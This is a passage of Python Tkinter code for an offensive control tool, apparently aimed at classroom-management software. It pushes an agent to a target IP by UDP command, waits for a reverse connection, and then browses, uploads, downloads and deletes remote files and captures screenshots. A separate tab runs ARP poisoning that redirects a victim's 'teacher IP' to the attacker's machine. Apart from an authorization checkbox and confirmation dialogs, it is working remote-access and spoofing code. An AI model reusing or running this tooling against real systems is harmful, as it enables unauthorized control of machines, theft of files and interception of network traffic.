        # R34：raw 字符串里写 "\\" 实际是两个字面反斜杠，默认路径会畸形
        self.v_remote_path = tk.StringVar(value=r"C:\Windows")
        self.e_path = ttk.Entry(bar, textvariable=self.v_remote_path)
        self.e_path.grid(row=0, column=1, sticky="we", padx=4)
        self.e_path.bind("<Return>", lambda _e: self._enter_path())
        ttk.Button(bar, text="↑", width=3, command=self._up_dir).grid(row=0, column=2)
        ttk.Button(bar, text="进入", width=6,
                   command=self._enter_path).grid(row=0, column=3, padx=2)
        ttk.Button(bar, text="刷新", width=6,
                   command=self._refresh).grid(row=0, column=4, padx=2)
        bar.columnconfigure(1, weight=1)

        box = ttk.Frame(f)
        box.grid(row=1, column=0, sticky="nsew", pady=(4, 0))
        self.tree_files = ttk.Treeview(box, columns=("name", "size", "mtime"),
                                       show="headings", height=10)
        for col, width in (("name", 320), ("size", 90), ("mtime", 150)):
            self.tree_files.heading(col, text=col)
            self.tree_files.column(col, width=width, anchor="w")
        fbar = ttk.Scrollbar(box, orient="vertical", command=self.tree_files.yview)
        self.tree_files.configure(yscrollcommand=fbar.set)
        self.tree_files.grid(row=0, column=0, sticky="nsew")
        fbar.grid(row=0, column=1, sticky="ns")
        self.tree_files.bind("<Double-1>", self._open_selected)
        self.tree_files.bind("<Return>", self._open_selected)
        box.rowconfigure(0, weight=1)
        box.columnconfigure(0, weight=1)

        btns = ttk.Frame(f)
        btns.grid(row=2, column=0, sticky="we", pady=(4, 0))
        for text, fn in (("下载", self._download), ("上传", self._upload),
                         ("新建目录", self._mkdir), ("重命名", self._rename),
                         ("复制到", self._copy_to), ("删除", self._delete),
                         ("截图", self._shot), ("复制路径", self._copy_remote)):
            ttk.Button(btns, text=text, command=fn).pack(side="left", padx=(0, 4))
        self.lbl_files = ttk.Label(f, text="双击目录进入，双击文件下载", foreground="#666666")
        self.lbl_files.grid(row=3, column=0, sticky="w", pady=(2, 0))
        f.rowconfigure(1, weight=1)
        f.columnconfigure(0, weight=1)

    def _build_agent_log(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="会话日志")
        self.alog = LogPanel(f, height=14)
        self.alog.pack(fill="both", expand=True)
        ttk.Button(f, text="清空", command=self.alog.clear).pack(anchor="e", pady=(4, 0))

    # ---- 状态与投放 ----------------------------------------------------
    def _agent_state(self, text, color="#666666"):
        self.lbl_state.config(text=text, foreground=color)

    def _alog(self, text, tag="info"):
        panel = getattr(self, "alog", None)
        if panel is not None:
            self.app.bg.post(lambda: panel.log(text, tag))

    def deploy(self):
        if not self.v_auth.get():
            self.log.log("投放 Agent 需勾选「已获授权」", "err")
            return
        if self._deploying:
            self.log.log("正在投放中，请等待或点「取消」", "warn")
            return
        host = self.v_ahost.get().strip()
        if not host:
            self.log.log("请先填写目标 IP", "err")
            return
        try:
            wait = max(10, int(self.v_wait.get() or 120))
        except ValueError:
            wait = 120
        auto = self.v_auto_port.get()
        try:
            http = 0 if auto else int(self.v_http.get() or 8080)
            rev = 0 if auto else int(self.v_rev.get() or 4444)
        except ValueError:
            self.log.log("端口必须是整数", "err")
            return
        ip = self.app.local_ip()
        self._deploying = True
        self._cancelled = False
        self.btn_deploy.config(state="disabled")
        self.btn_cancel.config(state="normal")
        self._agent_state("● 投放中…", "#b26a00")
        self._alog("本机地址 %s；目标 %s" % (ip, host), "info")

        mode = self._mode()
        interp = self.v_interp.get() or "auto"
        self._alog("目标端模式：%s%s" % (mode, "（解释器 %s）" % interp if mode == "python" else ""),
                   "info")

        # R37：旧会话在主线程取出后交给 worker 关，避免主线程阻塞、也避免
        # 投放线程与「断开」交叉写 self.session
        old_session, self.session = self.session, None

        def work():
            if old_session is not None:
                try:
                    old_session.stop()
                except Exception as exc:
                    self._alog("回收上一轮会话失败: %s" % exc, "warn")
            # R55：exfil_port 参数随回传端口功能一起删除（服务端默认 0）
            sess = S.AgentSession(bind="0.0.0.0", http_port=http, rev_port=rev,
                                  accept_timeout=wait,
                                  on_log=self._alog, on_agent=self._agent_ready,
                                  mode=mode, interp=interp)
            ports = sess.start(ip)
            res = S.deploy_agent_cmd3(host, sess.cmd3(ip))
            return sess, ports, res

        self.app.bg.submit(work, on_done=self._deploy_sent, on_error=self._deploy_failed)

    def _deploy_sent(self, payload):
        sess, ports, res = payload
        if self._cancelled:
            # 取消发生在投放途中：刚建好的服务端立刻回收，不再改界面
            self.app.bg.submit(sess.stop, on_done=lambda _r: None,
                               on_error=lambda e: self._alog("回收投放服务失败: %s" % e, "err"))
            return
        self.session = sess
        # R55：只显示脚本端口 / 反连端口（回传端口已随幽灵功能删除）
        self.lbl_ports.config(text="端口: 脚本 %d / 反连 %d · %s"
                             % (ports["http"], ports["rev"],
                                "Python" if self._mode() == "python" else "PowerShell"))
        self._alog("killallproc → sent=%s err=%s" % (res.get("sent"), res.get("error")),
                   "warn" if not res.get("sent") else "info")
        if not res.get("sent"):
            self._deploy_failed(IOError(res.get("error") or "UDP 发送失败"))
            return
        self._agent_state("● 等待反连…", "#b26a00")
        self._start_countdown(ports["rev"])

    def _deploy_failed(self, exc):
        self._deploying = False
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 投递失败", "#b00020")
        self._alog("投放失败: %s" % exc, "err")
        self.log.log("Agent 投放失败: %s" % exc, "err")

    def _start_countdown(self, rev_port):
        # Tk 变量必须在主线程读取（工作线程读 StringVar 会偶发假死）
        try:
            limit = max(10, int(self.v_wait.get() or 120))
        except (AttributeError, ValueError):
            limit = 120

        def loop():
            for left in range(limit, 0, -1):
                if self.agent is not None or self.session is None:
                    return
                tag = "#b26a00"
                self.app.bg.post(lambda l=left: self._agent_state(
                    "● 等待反连 %ds（端口 %d）" % (l, rev_port), tag))
                if self._watch_stop.wait(1.0):
                    return
            if self.agent is None:
                self.app.bg.post(lambda: self._deploy_timeout())
        self._watch_stop.clear()
        threading.Thread(target=loop, name="agent-countdown", daemon=True).start()

    def _deploy_timeout(self):
        self._deploying = False
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 反连超时", "#b00020")
        self._alog("等待反连超时：检查目标是否能访问本机端口、PowerShell 是否被策略拦截；"
                   "可点「投放 Agent」重试", "err")

    def _agent_ready(self, agent):
        self.agent = agent
        self.app.bg.post(self._on_online)

    def _on_online(self):
        self._deploying = False
        self._watch_stop.set()
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self.btn_bye.config(state="normal")
        greeting = (self.agent.greeting or "").replace("HELLO ", "")
        self._agent_state("● 已连接 %s" % greeting, "#1e7b34")
        self._alog("Agent 在线: %s" % greeting, "done")
        self._append_out("[已连接] %s\n" % greeting)
        self._start_watch()
        self._refresh(initial=True)

    def _start_watch(self):
        self._watch_stop.clear()

        def loop():
            while not self._watch_stop.wait(5.0):
                agent = self.agent
                if agent is None:
                    return
                if not agent.ping(3.0):
                    self.app.bg.post(self._on_lost)
                    return
        threading.Thread(target=loop, name="agent-watch", daemon=True).start()

    def _on_lost(self):
        self._agent_state("● 连接已断开", "#b00020")
        self._alog("Agent 心跳失败，连接已断开（可重新投放）", "err")
        self.btn_bye.config(state="disabled")
        self.agent = None

    def cancel_deploy(self):
        self._watch_stop.set()
        self._deploying = False
        # 取消途中才建好的会话由 _deploy_sent 回收（R37 竞态）
        self._cancelled = True
        session, self.session = self.session, None
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 已取消", "#666666")
        self._alog("已取消投放并关闭本地服务", "warn")
        if session is not None:
            # session.stop() 是串行关多个服务（0.5s 轮询），不能放主线程
            self.app.bg.submit(session.stop, on_done=lambda _r: None,
                               on_error=lambda e: self._alog("关闭投放服务失败: %s" % e, "err"))

    def disconnect(self):
        """断开 Agent（R37）。

        串行关 listener + 两个 HTTP 服务端（shutdown 轮询 0.5s）会冻结界面
        0.5-1.5 秒：主线程只收引用并切 UI，真正的关闭丢到后台线程，_closing 防重入，
        也不再和投放线程交叉写 self.session。
        """
        if self._closing:
            return
        self._closing = True
        self._watch_stop.set()
        agent, session = self.agent, self.session
        self.agent = None
        self.session = None
        self.btn_bye.config(state="disabled")
        self.btn_deploy.config(state="normal")
        self._agent_state("● 未连接", "#666666")
        self._alog("已断开 Agent 连接", "info")

        def work():
            if agent is not None:
                try:
                    agent.bye()
                except Exception as exc:
                    self._alog("发送退出指令失败: %s" % exc, "warn")
                try:
                    agent.close()
                except Exception as exc:
                    self._alog("关闭 Agent 连接失败: %s" % exc, "err")
            if session is not None:
                session.stop(close_agent=False)
            return True

        def done(_r):
            self._closing = False

        def failed(exc):
            self._closing = False
            self._alog("断开时回收服务失败: %s" % exc, "err")

        self.app.bg.submit(work, on_done=done, on_error=failed)

    # ---- 通用执行封装 --------------------------------------------------
    def _need(self):
        if self.agent is None or not getattr(self.agent, "alive", True):
            self.log.log("Agent 未连接，请先投放", "err")
            self._agent_state("● 未连接", "#666666")
            return False
        return True

    def _run(self, fn, on_done=None):
        def work():
            return fn()
        self.app.bg.submit(work, on_done=on_done,
                           on_error=lambda exc: self._alog("失败: %s" % exc, "err"))

    # ---- 文件操作 ------------------------------------------------------
    def _enter_path(self):
        self._refresh()

    def _refresh(self, initial=False):
        if not self._need():
            return
        path = self.v_remote_path.get().strip()
        if initial and not path:
            path = self.agent.pwd()
            self.v_remote_path.set(path)
        agent = self.agent

        def work():
            if initial or not path:
                return agent.pwd(), agent.ls(agent.pwd())
            return path, agent.ls(path)

        self._run(work, on_done=self._fill_files)

    def _fill_files(self, payload):
        path, entries = payload
        path = _norm_remote(path)
        self._cur_path = path
        self.v_remote_path.set(path)
        self._entries = {}
        self.tree_files.delete(*self.tree_files.get_children())
        for idx, entry in enumerate(entries):
            iid = "f%d" % idx
            self._entries[iid] = entry
            self.tree_files.insert("", "end", iid=iid, values=(
                entry["name"],
                "目录" if entry["dir"] else S.natural_size(entry["size"]),
                S.ticks_to_str(entry["ticks"])))
        self.lbl_files.config(text="%s · %d 项（双击目录进入 / 双击文件下载）"
                              % (path, len(entries)))

    def _up_dir(self):
        if not self._need():
            return
        # 统一规范化：避免默认值/手工输入里的双反斜杠让 remote_parent 算出畸形路径
        self.v_remote_path.set(_norm_remote(S.remote_parent(self.v_remote_path.get().strip())))
        self._refresh()

    def _selected_entry(self, quiet=True):
        sel = self.tree_files.selection()
        if not sel:
            if not quiet:
                self._alog("请先在列表里选中一项", "warn")
            return None
        return self._entries.get(sel[0])

    def _selected_remote(self):
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return None
        return S.remote_join(self._cur_path, entry["name"])

    def _open_selected(self, _evt=None):
        entry = self._selected_entry()
        if entry is None:
            return
        if entry["dir"]:
            self.v_remote_path.set(S.remote_join(self._cur_path, entry["name"]))
            self._refresh()
        else:
            self._download()

    def _download(self):
        if not self._need():
            return
        remote = self._selected_remote()
        if not remote:
            return
        entry = self._selected_entry()
        local = filedialog.asksaveasfilename(initialfile=entry["name"])
        if not local:
            return
        agent = self.agent
        size = entry["size"]
        self._xfer_start("下载 %s (%s)" % (entry["name"], S.natural_size(size)))
        self._run(lambda: agent.download(remote, local, size=size,
                                        progress=self._progress),
                  on_done=lambda n: self._xfer_done("下载完成 %s，%s"
                                                    % (local, S.natural_size(n))))

    def _upload(self):
        if not self._need():
            return
        local = filedialog.askopenfilename()
        if not local:
            return
        name = os.path.basename(local)
        remote = S.remote_join(self._cur_path, name)
        agent = self.agent
        self._xfer_start("上传 %s → %s" % (name, remote))
        self._run(lambda: agent.put_file(local, remote, progress=self._progress),
                  on_done=lambda n: self._after_upload(n, remote))

    def _after_upload(self, sent, remote):
        self._xfer_done("上传完成 %s，%s" % (remote, S.natural_size(sent)))
        self._refresh()

    def _mkdir(self):
        if not self._need():
            return
        name = self._ask("新建目录", "目录名")
        if not name:
            return
        remote = S.remote_join(self._cur_path, name)
        agent = self.agent
        self._run(lambda: agent.op("MKDIR", remote),
                  on_done=lambda _r: self._op_done("已创建 %s" % remote))

    def _rename(self):
        if not self._need():
            return
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return
        new = self._ask("重命名", "新名称", initial=entry["name"])
        if not new or new == entry["name"]:
            return
        src = S.remote_join(self._cur_path, entry["name"])
        dst = S.remote_join(self._cur_path, new)
        if not self.app.confirm("重命名\n%s\n→ %s" % (src, dst)):
            return
        agent = self.agent
        self._run(lambda: agent.op("REN", src, dst),
                  on_done=lambda _r: self._op_done("已重命名为 %s" % dst))

    def _copy_to(self):
        if not self._need():
            return
        remote = self._selected_remote()
        if not remote:
            return
        target_dir = self._ask("复制到", "目标目录", initial=self._cur_path)
        if not target_dir:
            return
        if not self.app.confirm("复制\n%s\n→ %s" % (remote, target_dir)):
            return
        agent = self.agent
        self._run(lambda: agent.op("CP", remote, target_dir),
                  on_done=lambda _r: self._op_done("已复制到 %s" % target_dir))

    def _delete(self):
        if not self._need():
            return
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return
        remote = S.remote_join(self._cur_path, entry["name"])
        kind = "目录（含全部内容）" if entry["dir"] else "文件"
        if not self.app.confirm("删除%s\n%s\n\n此操作不可恢复，确定继续？" % (kind, remote)):
            return
        agent = self.agent
        self._run(lambda: agent.op("RM", remote),
                  on_done=lambda _r: self._after_delete(remote))

    def _after_delete(self, remote):
        self._op_done("已删除 %s" % remote)
        self._refresh()

    def _shot(self):
        if not self._need():
            return
        path = filedialog.asksaveasfilename(defaultextension=".png",
                                            initialfile="screen.png",
                                            filetypes=[("PNG", "*.png")])
        if not path:
            return
        agent = self.agent
        self._run(lambda: agent.shot(),
                  on_done=lambda data: self._after_shot(path, data))

    def _after_shot(self, path, data):
        with open(path, "wb") as fh:
            fh.write(data)
        self._alog("截图已保存 %s (%s)" % (path, S.natural_size(len(data))), "done")

    def _copy_remote(self):
        remote = self._selected_remote()
        if not remote:
            return
        self.clipboard_clear()
        self.clipboard_append(remote)
        self._alog("已复制路径 %s" % remote, "info")

    def _op_done(self, text):
        self._alog(text, "done")
        self._append_out("[ok] %s\n" % text)

    def _ask(self, title, prompt, initial=""):
        from tkinter import simpledialog
        return simpledialog.askstring(title, prompt, initialvalue=initial,
                                      parent=self.winfo_toplevel())

    def _xfer_start(self, text):
        self._xfer_busy = True
        self.prog.configure(value=0)
        self.lbl_xfer.config(text=text + " …")

    def _progress(self, done, total):
        pct = 0 if not total else int(done * 100.0 / total)
        text = "%s / %s" % (S.natural_size(done), S.natural_size(total))
        self.app.bg.post(lambda: (self.prog.configure(value=pct),
                                  self.lbl_xfer.config(text="传输中 %d%%  %s" % (pct, text))))

    def _xfer_done(self, text):
        self._xfer_busy = False
        self.prog.configure(value=100)
        self.lbl_xfer.config(text=text)
        self._alog(text, "done")


    def shutdown(self):
        """退出钩子（R36）：停掉 Agent 连接、会话服务（三个 listener）、心跳线程与预设。"""
        self._closing = True
        self._watch_stop.set()
        self._deploying = False
        agent, session = self.agent, self.session
        self.agent = None
        self.session = None

        if agent is not None:
            def close_agent():
                try:
                    agent.bye()
                finally:
                    agent.close()
            _stop_with_timeout("Agent 连接", close_agent, self.log)
        if session is not None:
            _stop_with_timeout("Agent 会话",
                               lambda: session.stop(close_agent=False), self.log)
        self.pane.shutdown()


class Liss8045Tab(UdpBatchTab):
    """8045 LissHelper 页：共用三栏 + 「一键探测回包」（R54 与 9030 合并）。"""

    def __init__(self, parent, app):
        UdpBatchTab.__init__(self, parent, app, port=8045,
                             catalog=L, payload_api=LS, kind_label="8045")
        # 8045 链路响应比 9030 更短，超时沿用旧界面的 1.2s
        self.timeout = 1.2

    def _build_preset_area(self, parent):
        """发送区下方：本机探针一键回包（8045 独有）。"""
        line2 = ttk.Frame(parent)
        line2.pack(fill="x", pady=(3, 0))
        self.btn_probe = ttk.Button(line2, text="一键探测回包", command=self.probe)
        self.btn_probe.pack(side="left")
        ttk.Label(line2, text="本机探针 → probe8045_output/", foreground="#666666",
                  wraplength=240, justify="left").pack(side="left", padx=(6, 0))

    def probe(self):
        host = self._first_target("探针")
        if host is None:
            return

        def work():
            return LS.probe(out_dir=os.path.abspath("probe8045_output"),
                            host=host, on_log=None)
        self.app.bg.submit(work, on_done=self._probe_done,
                           on_error=lambda e: self.log.log("探针失败: %s" % e, "err"))

    def _probe_done(self, result):
        """C3：probe() 改为返回 dict；过渡期兼容旧的 int 退出码（0=成功）。"""
        if isinstance(result, dict):
            status = result.get("status") or "未知"
            violations = result.get("violations")
            out_dir = result.get("out_dir") or "probe8045_output"
            extra = "" if violations is None else "，违规 %d 项" % violations
            self.log.log("探针完成: %s%s（详见 %s/summary.md）" % (status, extra, out_dir),
                         "done")
            return
        if isinstance(result, int):
            ok = result == 0
            self.log.log("探针完成: %s（退出码 %d）" % ("成功" if ok else "有违规", result),
                         "done" if ok else "warn")
            return
        self.log.log("探针完成: %r" % (result,), "done")


class ArpTab(ttk.Frame):
    def __init__(self, parent, app):
        ttk.Frame.__init__(self, parent, padding=6)
        self.app = app
        # R36：投毒循环的停止标志（服务层 poison() 没有停止参数，这里分片调用）
        self._arp_stop = threading.Event()
        self._poisoning = False
        left = ttk.LabelFrame(self, text="二层投毒（需 root）", padding=6)
        left.grid(row=0, column=0, sticky="nsw", padx=(0, 6))
        self.v_iface = tk.StringVar(value="eth0")
        self.v_vip = tk.StringVar(value="10.13.0.57")
        self.v_vmac = tk.StringVar(value="02:00:00:00:00:0b")
        self.v_tip = tk.StringVar(value="10.13.0.200")
        self.v_tmac = tk.StringVar(value="02:00:00:00:00:0c")
        self.v_int = tk.StringVar(value="2")
        self.v_count = tk.StringVar(value="10")
        for i, (label, var) in enumerate([("接口", self.v_iface), ("受害 IP", self.v_vip),
                                          ("受害 MAC", self.v_vmac), ("教师 IP", self.v_tip),
                                          ("教师 MAC", self.v_tmac), ("间隔秒", self.v_int),
                                          ("次数(0=持续)", self.v_count)]):
            labeled_entry(left, label, var, width=20, row=i)
        btns = ttk.Frame(left)
        btns.grid(row=7, column=0, columnspan=2, sticky="we", pady=4)
        ttk.Button(btns, text="试运行(dry)", command=self.dry).pack(side="left")
        ttk.Button(btns, text="投毒", command=self.poison).pack(side="left", padx=4)
        ttk.Button(btns, text="恢复", command=self.restore).pack(side="left")

        lab = ttk.LabelFrame(self, text="netns 实验（root）", padding=6)
        lab.grid(row=1, column=0, sticky="nwe", pady=(6, 0))
        self.v_out = tk.StringVar(value="/tmp/arp_lab.json")
        labeled_entry(lab, "结果 JSON", self.v_out, width=24, row=0)
        self.v_keep = tk.BooleanVar(value=False)
        ttk.Checkbutton(lab, text="保留 netns", variable=self.v_keep).grid(row=1, column=0, columnspan=2, sticky="w")
        ttk.Button(lab, text="运行实验", command=self.lab).grid(row=2, column=0, columnspan=2, sticky="we", pady=4)
        ttk.Label(lab, text="复现 baseline → poison → restore 三段链路", foreground="#666666").grid(
            row=3, column=0, columnspan=2, sticky="w")

        right = ttk.LabelFrame(self, text="日志", padding=4)
        right.grid(row=0, column=1, rowspan=2, sticky="nsew")
        self.log = LogPanel(right, height=22)
        self.log.pack(fill="both", expand=True)
        ttk.Button(right, text="清空", command=self.log.clear).pack(anchor="e")
        self.rowconfigure(0, weight=1)
        self.columnconfigure(1, weight=1)

    def _log_async(self, text, tag="info"):
        """把日志切回主线程：工作线程里直接碰 Tk 会造成偶发假死/异常。"""
        self.app.bg.post(lambda: self.log.log(text, tag))

    def dry(self):
        try:
            frame = ARP.poison(self.v_iface.get(), self.v_vip.get(), self.v_vmac.get(),
                               self.v_tip.get(), attacker_mac=None, dry_run=True,
                               on_log=lambda t: self._log_async(t))
            self.log.log("ARP 帧 %d B: %s" % (len(frame), frame.hex()), "info")
        except Exception as exc:
            self.log.log("失败: %s" % exc, "err")

    def poison(self):
        if not self.app.confirm("ARP 投毒会把受害机的教师 IP 指到本机，仅限授权环境。继续？"):
            return
        iface, vip, vmac = self.v_iface.get(), self.v_vip.get(), self.v_vmac.get()
        tip = self.v_tip.get()
        try:
            interval = float(self.v_int.get() or 2)
            count = int(self.v_count.get() or 0)
        except ValueError:
            self.log.log("间隔/次数必须是数字，已按 2s 且持续发送处理", "warn")
            interval, count = 2.0, 0
        if interval <= 0:
            interval = 2.0
        self._arp_stop.clear()
        self._poisoning = True

        def work():
            # 服务层 poison() 只能靠 count 结束，这里按 count=1 分片发：
            # 每片之间用可被 shutdown() 打断的 wait，退出时不会把进程卡住（R36）
            sent = 0
            first = True
            while not self._arp_stop.is_set():
                ARP.poison(iface, vip, vmac, tip, interval=interval, count=1,
                           on_log=(lambda t: self._log_async(t)) if first else None)
                first = False
                sent += 1
                if count and sent >= count:
                    break
                if self._arp_stop.wait(interval):
                    break
            return sent

        self.app.bg.submit(work, on_done=self._poison_done,
                           on_error=lambda e: self.log.log("投毒失败: %s" % e, "err"))

    def _poison_done(self, sent):
        self._poisoning = False
        if self._arp_stop.is_set():
            self.log.log("投毒已停止，共发送 %s 帧" % sent, "warn")
        else:
            self.log.log("投毒结束，发送 %s 帧" % sent, "done")

    def shutdown(self):
        """退出钩子（R36）：通知投毒循环停下（netns 实验无停止入口，只能等它跑完）。"""
        self._arp_stop.set()
        self._poisoning = False

    def restore(self):
        iface, vip, vmac = self.v_iface.get(), self.v_vip.get(), self.v_vmac.get()
        tip, tmac = self.v_tip.get(), self.v_tmac.get()

        def work():
            return ARP.restore(iface, vip, vmac, tip, tmac,
                               on_log=lambda t: self._log_async(t))
        self.app.bg.submit(work, on_done=lambda n: self.log.log("恢复完成", "done"),
                           on_error=lambda e: self.log.log("恢复失败: %s" % e, "err"))

    def lab(self):
        out_path = self.v_out.get()
        keep = bool(self.v_keep.get())

        def work():
            return ARP.run_lab(out_path=out_path, keep=keep)
        self.app.bg.submit(work, on_done=lambda rc: self.log.log("实验结束 rc=%s" % rc, "done"),
                           on_error=lambda e: self.log.log("实验失败: %s" % e, "err"))